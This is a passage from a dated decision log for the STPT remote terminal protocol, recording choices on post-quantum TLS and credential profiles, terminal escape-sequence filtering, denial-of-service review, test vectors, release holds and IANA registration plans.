- 2026-11-29: Allocate method 2 to CTAP2 Ed25519 with a signed user-presence flag. Preserve method 1 and its existing key entries. The administrator enrolls the public credential per Account. The server requires a fresh exporter-bound assertion at each authentication. Manufacturer certification and persistent counter policy are outside this profile.

# 49 Post-quantum Server Identity (PI005)

- 2026-11-29: Use one registered TLS signature scheme, ML-DSA-65, so TLS can authenticate the existing Raw Public Key form before HELLO. Preserve the full-SPKI fingerprint and address pin. A required post-quantum identity fails closed, including on reconnect. Migration requires an independently verified fingerprint because the existing rotation proof encodes two fixed-size Ed25519 keys. RI006 tracks implementation. User credentials and hybrid key exchange retain their separate profiles.

# 50 Organizational certificates (PI006)

- 2026-11-29: Bind Server CA trust to an explicitly configured address and anchor. An Ed25519 leaf authenticates its DNS name or IP address. Keep Account selection after TLS. Method 3 binds the leaf certificate to the exporter and an administrator-managed Account, issuer, principal and rights mapping. Limit user leaf lifetime to 24 hours. Program 0.7.6-0 implements RI007 with explicit per-address trust bundles and issuer-scoped Account/URI grant mappings.
- 2026-11-29: Program 0.7.7-0 applies updated user CA bundles and grants together at authentication, including reconnects. Established Connections retain their granted rights. Offline checks use the same trust and grant rules.

# 51 Threat model and Server privilege separation (PJ001)

- 2026-11-29: Adopt the [draft threat model](PROTOCOL.md#threat-model-pj001-draft) as the basis for RJ001. The Client owns local consent, the Server binds authenticated Account rights to operations, and the OS enforces Account authority. Evaluate compromise of the network-facing component separately from compromise of the host.
- Open for RJ001: assign login verification, key custody, privileged operations and cleanup to concrete components. Document the evidence each component can trust and the isolation achievable on Unix and Windows.

# 52 Client terminal protection (PJ003)

- 2026-12-07: The [draft rendering allowlist](PROTOCOL.md#default-terminal-rendering-allowlist) defines the xterm-compatible baseline for colours, cursor, screen editing and application input modes. RJ003 will verify this profile on both primary Client platforms.

- 2026-12-07: The [PJ003 draft](PROTOCOL.md#client-terminal-protection-pj003-draft) develops the preliminary direction in §7. It proposes enabling targeted protection by default at local terminal destinations. The threat table pairs each proposed default with an RJ003 acceptance check.
- 2026-12-07: Adopt a default allowlist for local terminal rendering, superseding the preliminary blocklist direction in §7. Unknown commands and commands with unsupported parameters are suppressed as a whole. Incomplete controls remain pending across messages with bounded state and are discarded when the rendering stream or Attachment ends. This trades support for unknown emulator extensions for predictable local effects.

Decisions following review against §15.11 (2026-12-07):

- Decided 2026-12-08: on lossless resume, continue the filters from a checkpoint bound to the Session, rendering destinations and exact next raw output offset (§15.11 and PJ003).
- Decided 2026-12-08: after output loss or attach without a matching checkpoint, filter the available suffix from its first byte in the initial state. This can display printable payload whose introducer was lost. Replay selection and raw offset accounting remain as specified in §15.11.
- Decided 2026-12-08: adopt fixed inclusive limits of 256 bytes per ESC/CSI command and 4096 repetitions per REP. CAN and SUB cancel pending controls. ESC restarts an ESC/CSI command. Inside strings it can begin two-byte ST. OSC also accepts BEL. Raw and UTF-8-encoded C1 controls cannot terminate strings. In text, replace each maximal ill-formed UTF-8 subpart with U+FFFD and suppress encoded C1 controls. See [parser recovery and RJ003 boundary examples](PROTOCOL.md#parser-recovery-and-rendering-limits).
- Decided 2026-12-08: restore affected local terminal settings at handoff after normal exit, detach or Connection loss. Restore known pre-attach values exactly and apply the [PJ003 per-setting fallbacks](PROTOCOL.md#local-terminal-restoration) only to affected emulator settings with unknown initial values. Change OS settings only after saving them. Track the terminal across lossless resume with continuous ownership and defer cleanup until handoff. RJ003 checks all four paths from non-default local settings.
- Decided 2026-12-08: validate the entire TERMINAL_ATTACHED key 3 byte string before applying any switch. Ignore malformed or unsupported contents in full and continue attach with independent output parser state. Skip the field on lossless resume only with continuous terminal ownership and a matching checkpoint. After handoff, reacquire a local snapshot, initialize the filter and apply valid key 3 before output even at the same offset. See [§15.11 and the paired RJ003 checks](PROTOCOL.md#client-filter-state-on-reconnect).

# 53 Consolidated security considerations (PJ002)

- 2026-12-08: Reviewed the [security summary](PROTOCOL.md#existing-protocol-safeguards-and-residual-risks) against §16 and §17. It now distinguishes Account-authorized access on the Server from locally approved access on the Client and records the limits of transfer verification, retry and revocation.

# 54 Target cryptographic profiles and reserves (2026-12-12)

Adopt [§6.7](PROTOCOL.md#67-transport-and-server-signature-profiles-pb013-pi008) as the migration target. PB010/RB008 cover the enhanced HQC reserve and PI007/RI008 cover its SLH-DSA counterpart for Server signatures. Keep reserve selection explicit. A TLS failure never authorizes switching algorithms or changing trust. Test each profile with a valid peer, a classical-only peer, fragmented and reordered Initials, loss, reattach and attempted profile downgrade.

- PB013. ML-KEM-768 and ML-KEM-1024 share a mathematical family. SecP256r1MLKEM768 is a potential interoperability option with the same KEM as X25519MLKEM768. The pinned rustls 0.23.48 provider lacks the combined SecP384r1MLKEM1024 group. Require provider support and interoperability tests before activation.
- PB010. Evaluate a hybrid with HQC for code-based diversification. The [TLS proposal](https://datatracker.ietf.org/doc/draft-preussmattsson-tls-hqckem/) includes combinations with a classical component and ML-KEM. Require stable identifiers, reviewed implementations and measured handshake costs. [NIST selection](https://csrc.nist.gov/News/2025/hqc-announced-as-a-4th-round-selection)
- PB014. [NTS-KEM merged with Classic McEliece in February 2020](https://doi.org/10.6028/NIST.IR.8309). Track a separately released successor if one appears. The smallest [ISO parameter set](https://classic.mceliece.org/iso.html) has a [524,160-byte public key](https://classic.mceliece.org/impl.html), exceeding the [65,535-byte TLS key_exchange field](https://www.rfc-editor.org/rfc/rfc8446.html#section-4.2.8). QUIC fragmentation cannot change that limit.
- PB014. Evaluate [FrodoKEM-976 and -1344 hybrids](https://datatracker.ietf.org/doc/draft-josefsson-chempat/) for unstructured LWE. Measure the first flight against the initial congestion window. A ClientHello that requires an ACK to finish transmission conflicts with silent admission. Include [BIKE](https://csrc.nist.gov/pubs/ir/8545/final) in the code-based comparison.
- PI007 and PI010. Evaluate [SLH-DSA](https://csrc.nist.gov/pubs/fips/205/final) for the enhanced reserve. Shortlist FAEST, MAYO and SQIsign for distinct assumptions and compare key and signature sizes, signing latency, verification cost under load, side-channel review and TLS integration. These are [NIST evaluation candidates](https://csrc.nist.gov/pubs/ir/8610/final). No candidate gains a wire identifier through this review.

- Decided 2026-12-12 (PB013). Select exactly one RFC 10024 group per endpoint before TLS. Baseline uses 0x11EC and enhanced uses 0x11ED. Requiring the matching first-flight share avoids retry-based negotiation and preserves UDP silence. The original PB013 decision excluded AES-128-GCM from negotiated suites (revised 2026-12-16). QUIC v1 uses it separately for Initial packets. Identity migration remains tracked by PI008 and PI009.
- Revised 2026-12-16 (draft-113). Both profiles require support for TLS_AES_128_GCM_SHA256 again. This lets rustls use its standard QUIC Initial setup. STPT clients list AES-128-GCM last to preserve the existing preferences. The [NIST post-quantum FAQ](https://csrc.nist.gov/projects/post-quantum-cryptography/faqs) supports continued use of AES-128.
- Implemented 2026-12-12 (RB011, program 0.7.26-0). The local rustls 0.23.48 patch adds group 0x11ED using its existing AWS-LC hybrid mechanism. OpenSSL 4.1.1 completed both QUIC profiles with Server raw public key verification. Windows and Debian loopback tests cover UDP silence for incompatible groups and absent matching shares.

# 55 Profile-bound Server signatures (PI008)

Decided 2026-12-12. Baseline requires ML-DSA-65 and enhanced requires ML-DSA-87 for raw and X.509 Server identities. Check the offered signature scheme before releasing any UDP output. Rotation v2 binds both complete SPKIs and the address. A separate fingerprint-verified live probe migrates legacy pins or changes profiles. Keep user credentials under PI009 and CA issuance separate from the Server's TLS proof of possession.

# 56 User credentials (PI009)

- Decided 2026-12-12. Reserve retired methods 1–3. Methods 4 and 5 bind the complete ML-DSA SPKI to the Account, method and exporter. A certificate proof also covers the leaf hash. All three FIPS 204 parameter sets are independent of transport selection. SHA-256 of the SPKI fits existing 32-byte Session identity fields. An Ed25519 token cannot supply this proof. Require fresh enrollment and explicit grants.
- Implemented 2026-12-12 (RI010, program 0.7.28-0). Generate ML-DSA-65 by default. Keep the credential choice independent of the Server transport profile. Verify exact SPKI equality for raw grants and certificate leaves. Keep the Account as Session owner and use the credential fingerprint for attribution.

# 57 Denial of service (PJ004)

- Decided 2026-12-12. Preserve §6.2 silence even under load. Retry cannot protect the work needed to accept a complete ClientHello. Review that work separately from Established Connection deadlines and Account admission.
- The [PJ004 review](PROTOCOL.md#denial-of-service-pj004-draft) covers both Endpoints. Local capacity varies by host and cryptographic profile. Keep existing protocol limits and error scopes, and evaluate aggregate work and retained resources across Connection lifetimes. No new wire fields or error codes.

# 58 Keystroke timing (PJ005)

- Decided 2026-12-12. Negotiate [terminal-cover](PROTOCOL.md#keystroke-timing-pj005-draft) as capability 6 and require explicit selection per writable PTY Attachment. Keep ordinary terminals compatible. A Client requesting cover must retain that requirement across reconnect.
- Pace both directions from attach through idle periods to reduce input and echo timing signals. A separate cell type keeps empty cover distinct from terminal data. The 20 ms period budgets one tick each for input and echo. The one-byte count leaves 254 data bytes per cell. These draft parameters trade continuous bandwidth and slower bulk output for a predictable application schedule. RJ005 must measure the actual packet traces and interactive cost.

# 59 Protocol test vectors (PK002)

- ✅ 2026-12-13 Pair each abstract message with its exact framed bytes in [vectors.json](vectors.json). Separate invalid inputs from valid messages because a negotiated capability or stream phase can change the outcome for identical bytes.
- Preserve the public verification inputs for one randomized ML-DSA signature. Test implementations can verify the proof without sharing a signing key or reproducing signer randomness.

# 60 liboqs evaluation (PK006)

Decided 2026-12-13. Use [liboqs 0.17.0](https://github.com/open-quantum-safe/liboqs/releases/tag/0.17.0) in an optional offline RK008 test executable. Its C interface supports multiple parameter sets and [seeded KEM operations](https://github.com/open-quantum-safe/liboqs/blob/0.17.0/src/kem/kem.h). Keep the native build and test randomness outside the STPT binary, default build and release packages. This source review leaves execution and measurements to RK008.

## Independence

The [liboqs implementation list](https://github.com/open-quantum-safe/liboqs/blob/0.17.0/README.md) and STPT's locked `aws-lc-sys` 0.47.0 show shared mlkem-native and mldsa-native ancestry (see AWS-LC `crypto/fipsmodule/{ml_kem,ml_dsa}/fips202_glue.h`). Agreement checks integration but cannot rule out a shared implementation error. A second language binding to liboqs has the same limitation.

Use Go 1.27 standard library [crypto/mlkem](https://pkg.go.dev/crypto/mlkem@go1.27.0) and [crypto/mldsa](https://pkg.go.dev/crypto/mldsa@go1.27.0) as the proposed separate implementation. Confirm independent source for each selected backend. Record exact revisions, build options, platform, backend and vector source with its digest. Report missing algorithms or unverified independence as gaps. Never count them as passes.

## RK008 acceptance

Run on Windows 11 and Debian amd64 with public test inputs only. Pin known answers independently of the run, for example from [NIST ACVP](https://github.com/usnistgov/ACVP-Server/tree/master/gen-val/json-files), matching the operation and parameter set. Check lengths before passing buffers to C.

* **ML-KEM-768 and -1024.** Expand the same 64-byte `d || z` seed on both sides and compare raw encapsulation keys. Use the 32-byte test input `m` for deterministic liboqs encapsulation and compare ciphertext and secret with the fixture. Decapsulate on both sides and compare the 32-byte secrets. Also encapsulate with the peer and decapsulate in liboqs. Flip one ciphertext bit at fixed length and require matching implicit rejection secrets distinct from the original. Reject truncated inputs separately.
* **Pure ML-DSA-44, -65 and -87.** Verify fixed valid and invalid signatures and cross-verify fresh signatures in both directions with empty context. Change one message or signature bit and require rejection. Randomized signatures need not match byte for byte.
* **PK002 method 4.** Follow [VECTORS.md](VECTORS.md). Validate the ML-DSA-65 SPKI and extract its raw public key for both verifiers. Keep the complete DER in the signed CBOR. Verify field 3 over the reconstructed unframed bytes, then change only the exporter and require both verifiers to reject the original proof.

Implemented 2026-12-13 (RK008, program 0.7.33-0). [Windows 11 and Debian 12 results](https://github.com/berbunda/stpt/blob/main/docs_en/RK008_REVIEW.md) cover 145 ACVP cases per platform. Go 1.27.4 and liboqs 0.17.0 agreed on shared-seed public keys, bidirectional exchanges, implicit rejection, signature verification and PK002 exporter binding. Deterministic ACVP encapsulation replay used liboqs alone.

## Candidate coverage

For PB014, liboqs can measure FrodoKEM-976 and -1344 and BIKE, with HQC as a PB010 comparison. Classic McEliece is disabled by default and scheduled for removal. Its key size already exceeds the TLS limit discussed in §54. Measure the complete hybrid ClientHello against the initial flight budget separately.

For PI010, the release includes SLH-DSA, FAEST, MAYO and SQIsign. Pin the exact variant and revision because MAYO changed parameters under existing names in 0.17.0. Compare key and signature sizes, signing latency and verification under load. Side-channel review and TLS integration remain open for each candidate. This decision assigns no wire identifiers.

# 61 Conformance scenarios (PK003)

Decided 2026-12-13. Pair the [PK002 examples](VECTORS.md) with [role-specific scenarios](CONFORMANCE.md). Check the scope of each failure and the state left behind. A frame alone cannot demonstrate that a Session survived a disconnect or that consent preceded file access. Distinguish missing evidence from inapplicable optional behavior. The suite documents tests, makes no implementation claim and leaves final-version criteria to PK004.

# 62 First final wire version and program 1.0 (PK004)

Decided 2026-12-13. Apply [separate release decisions](../docs_en/RELEASE_CRITERIA.md) to the protocol and the program. Propose the first nonzero final value, `0x00000001`, for publication only after the wire criteria pass. A distinct value prevents draft-only peers from silently agreeing to final semantics. Preserve draft fixtures and test mixed offers without requiring dual support.

A final protocol needs a complete schema, settled identifiers, independent interoperability evidence and a security review. Program approval additionally depends on the actual binaries, platform matrix, migration and release provenance. Reserve research including PB019 and PI015 remains outside the release scope unless explicitly adopted. PK004 approves the criteria only.

# 63 Feature scope for 1.0 (PL001)

Decided 2026-12-14. Freeze the [candidate scope](PROTOCOL.md#scope-for-stpt-10-pl001) at the draft-102 feature set. Keep both transport profiles, both Server trust modes, user methods 4 and 5 and all six negotiated capabilities. Independent selection lets peers omit facilities they cannot safely provide, subject to capability 3 requiring 2. Keep platform availability separate from wire semantics. Reserve algorithms and UDP forwarding remain deferred.

PL002 amends this scope only for TLS resumption (§64). The active wire version and draft fixtures remain unchanged.

# 64 Section review for 1.0 (PL002)

Decided 2026-12-14. Adopt the [section dispositions](PROTOCOL.md#section-review-for-stpt-10-pl002) in draft-104. The former §6.2 permission for PSK resumption conflicts with mandatory CertificateVerify on every handshake (§9.5). [TLS 1.3 §2.2](https://www.rfc-editor.org/rfc/rfc8446.html#section-2.2) omits that proof even with a fresh key share. Preserve both profile proofs and defer resumption. Session reattach and file resume still work over a new authenticated Connection. In CA mode distinguish issuer algorithms from the Server proof.

Keep malformed CBOR fatal. An unsupported individual offer can be skipped inside a valid HELLO, while an invalid selection fails negotiation. Distinguish an unsupported Channel kind from prohibited use of an assigned kind. An unselected mount action on a valid kind-3 Channel is refused before prompting. A MOUNT_CALL without capability 3 violates §11.4.

For PK001 distinguish creation from attach, exclude known keys from extension entries and enforce the fixed cell length outside the general frame grammar. Termination drains existing Attachments without reopening the Session. A crossing FIN cannot establish application receipt. Stronger acknowledgement would require a new exchange.

Recheck these cases under W2 and W4–W6, including both trust modes on reconnect and issuer negotiation. PK002 contains no TLS handshake. Keep the draft corpus as historical evidence only. Registration remains with PK005/PL004 (W3), independent interoperability with PL006 (W5). The project name expansion has no wire effect. This review supplies W1 material without approving a release.

# 65 Standalone CDDL (PK001)

Decided 2026-12-14. Publish [stpt.cddl](stpt.cddl) and the [validation guide](SCHEMA.md) for draft-104. Use a single root for the 40 assigned messages and a separate local signing input. Keep the QUIC length outside CBOR. Select complete map variants before allowing extension fields. This preserves unknown integer keys while excluding known fields belonging to another variant.

The grammar describes payload structure. A receiver must distinguish a malformed envelope, an unsupported proposal and a state violation. In particular a bad individual capability offer is ignored while an invalid selection closes the Connection. The Session list uses the existing 32-byte SPKI digests as specified by its fields and §12.7. Draft-105 corrects the conflicting display note.

The initial parse and PK002 checks are recorded in SCHEMA.md. PL003 still requires a candidate-wide review of identifiers, field constraints and semantic checks.

# 66 Schema and allocation review (PL003)

Decided 2026-12-14. The [W2 review](../docs_en/PL003_REVIEW.md) compares draft-105 with PK001 and PK002. Draft-106 distinguishes assigned capability IDs from the public allocation range and gives GREASE precedence only in the two relevant namespaces. Preserve unknown advertised method IDs including zero while excluding retired methods. Model unknown access actions and mount operations for scoped refusal. Require positive download resume lengths and offsets while allowing empty upload prefixes.

Use the §13.2 scope table for REQUEST_RESULT. Zero confirms success. Reject known codes belonging only to stream or Connection errors and preserve the INTERNAL_ERROR fallback for unknown codes. The review records a Client implementation gap for PL006 and RL002. No wire identifier or fixture changed. Repeat W2 on the frozen candidate.

# 67 ALPN and UDP application policy (PK005) — superseded by §74

Decided 2026-12-14. Keep `stpt` as the sole proposed ALPN for both profiles. Request the same service name and one UDP User Port without numerical preference. The [registry check and draft applications](../docs_en/PK005_IANA.md) record both procedures. The unassigned System Port 843 provides no portable identity guarantee and STPT needs no privileged port. Retain the current draft default only for compatibility. Require explicit ports in candidate deployments pending formal adoption.

2026-12-23 (PL010). Draft-115 removes implicit UDP 843 pending adoption of an IANA assignment (§6.6, PL010). No message format changes. Both endpoints specify ports explicitly until adoption. A different port requires a fresh trust decision.

Historical status. PK005 was superseded before either application was filed. See §74 for the current scope.

# 68 Endpoint changes and verification probes (PL004)

Decided 2026-12-14. Apply the provisional identifiers in §67 to both profiles and both trust modes. The [PL004 review](../docs_en/PL004_REVIEW.md) records deployment steps, tests and remaining release checks. Keep the public destination host and effective UDP port together through lookup, rotation, reconnect and configuration upgrades. Preserve the existing proof format. A port change creates another trust address even if the same key is served. A translated listener port, DNS resolution or path migration cannot change that address.

Require ALPN verification on normal handshakes and identity probes. Only normal handshakes proceed to HELLO. Keep the certificate reference host separate from the port that selects organizational policy. An ALPN change alone cannot authorize a new identity. No registry result is assumed. W3 remains blocked until PK007 is resolved and the adopted values have been checked.
# 69 Isolated version transition tests (PL005)

Decided 2026-12-14. Preserve PK002 and PK003 at their original draft versions. Publish [candidate expectations](CONFORMANCE-1-candidate.md) and separate format 1 frames for proposed version 1. Restrict mixed support to controlled tests. A shared version list in a running process would let one role mask a mismatch in the other. Give each test peer its own enabled set and check both roles against explicit outcomes.

Exclude deprecated values from local offers and selections. Check the Client's current policy even for a value in a saved offer. A value wider than 32 bits violates §11.1 even alongside a common version. Reserve VERSION_NEGOTIATION_FAILED for well-formed offers with no common permitted version. The [W4 results](../docs_en/PL005_REVIEW.md) leave publication and the draft retirement decision open.

# 70 Evidence for candidate interoperability (PL006)

Decided 2026-12-14. Keep [requirement traceability](../docs_en/PL006_INDEX.md) separate from [observed outcomes](../docs_en/PL006_REVIEW.md). Preserve source order and polarity so that adjacent obligations remain individually addressable. Validate the index again when the specification changes.

For W5, use independent STPT framing, authentication input and state transitions opposite each production role. The test peer can share transport, generic CBOR and primitive cryptography. Verify loss by QUIC idle expiry and continuity by Session ID, a fresh Attachment and the resumed byte position. Exercise optional selections on fresh Connections, including refusal of unsolicited selections. Distinguish protocol selection, user authority and native platform support. These observations leave W6 and the final wire decision open.

# 71 Admission, profile interoperability and residual risks (PL007)

Decided 2026-12-14. Retain the two §6.7 profiles. Require evidence that a complete first Client flight can arrive under §6.2 silence. Test each allowed suite independently and distinguish raw TLS bytes, UDP payloads, reassembly bounds and amplification credit.

The Server can accept a usable hybrid share and still fail ALPN. At that point report the §6.3 QUIC close. Gate the exception on a local failure after key exchange. A peer-supplied code or SNI alone cannot authorize output. Recheck the TLS processing order on provider changes.

The [W6 review](../docs_en/PL007_REVIEW.md) records the corrected behavior, independent primitive evidence and remaining pre-authentication resource risks for RL003. Leave the final wire decision to PL008.

# 72 First final wire decision (PL008)

Decided 2026-12-14. [Hold publication](../docs_en/PL008_DECISION.md) under PK004. W1 and W2 passed. W3 and W5 lack required evidence. W4 and W6 failed on the same unresolved §13.2 Client behavior. No release, final identifier activation or draft retirement follows from the completed preparation items.

Keep PK005 open. Require corrected request error handling and an independent regression under RL007, and complete the selected and inactive feature record under PL009. Reassess the frozen inputs before publication. Keep the §13.5 capacity findings under RL003 and the program decision separate.

2026-12-20. [PL009 results](../docs_en/PL009_REVIEW.md) cover selected and inactive capabilities 1–6 in both roles. Include them alongside RL007 in the next W1–W6 assessment. The HOLD remains in force.

2026-12-23. PL014 retains the active wire version and the PL008 hold. The [review](../docs_en/PL014_REVIEW.md) separates documentation findings from the registration choice under PK005.

# 73 Specification presentation (PL015)

2026-12-23. [Draft-116](PROTOCOL.md) follows [§1.9](../docs_en/RULES.md). The ordered example illustrates one successful exchange. The [vector set](VECTORS.md) still contains independent samples. Implementation notes describe particular builds. The numbered sections and Security Considerations govern behavior. The [IANA proposals](PROTOCOL.md#iana-considerations) preserve the pending PK005 decision. No change to wire versions, fields or port defaults.

# 74 Explicit UDP ports and service name only (PK007)

Decided 2026-12-26. [Draft-117](PROTOCOL.md) supersedes §67 and the original UDP 843 default. Operators already distribute the endpoint. First contact by hostname alone does not justify reserving a global number. Keep the explicit destination and listener ports in both profiles for 1.0, including after registration. Never infer a port from the service name. Changing the public port changes the trust address (§9.7).

[PK007](../docs_en/PK005_IANA.md) replaces PK005. Seek ALPN `stpt` and the UDP service name `stpt` only. No port application was filed or refused. [W3](../docs_en/RELEASE_CRITERIA.md) still requires both identifier decisions and checks of explicit configuration. The PL008 hold continues.

# 75 Public references for PK007 (PL011)

2026-12-27. Use the same English draft-117 revision for ALPN and the UDP service name. [PL011](../docs_en/PL011_REVIEW.md) records the commit, references and checks. The publication fixes the reference for review. It does not activate wire version 1 or assign a port.

# 76 PK007 application review (PL013)

2026-12-27. [PL013](../docs_en/PK005_IANA.md#pl013) is complete. Use the shortened service description to fit the form. File the two applications separately. The PL008 hold and W3 requirements remain in effect.

# 77 Notifying IANA of STPT changes

2026-12-27. Apply the [PK007 policy](../docs_en/PK005_IANA.md#when-to-notify-iana) separately to ALPN and the UDP service name. Assess compatibility and registry accuracy. Ship urgent fixes without waiting for IANA.

# 78 ALPN only (PK008)

2026-12-27. This supersedes the two-request plan in §§74–77. [PK008](../docs_en/PK005_IANA.md) continues the pending ALPN request. No service name or port application was filed. Reconsider the service name only if IANA recommends it. W3 still requires an ALPN outcome and explicit port checks.
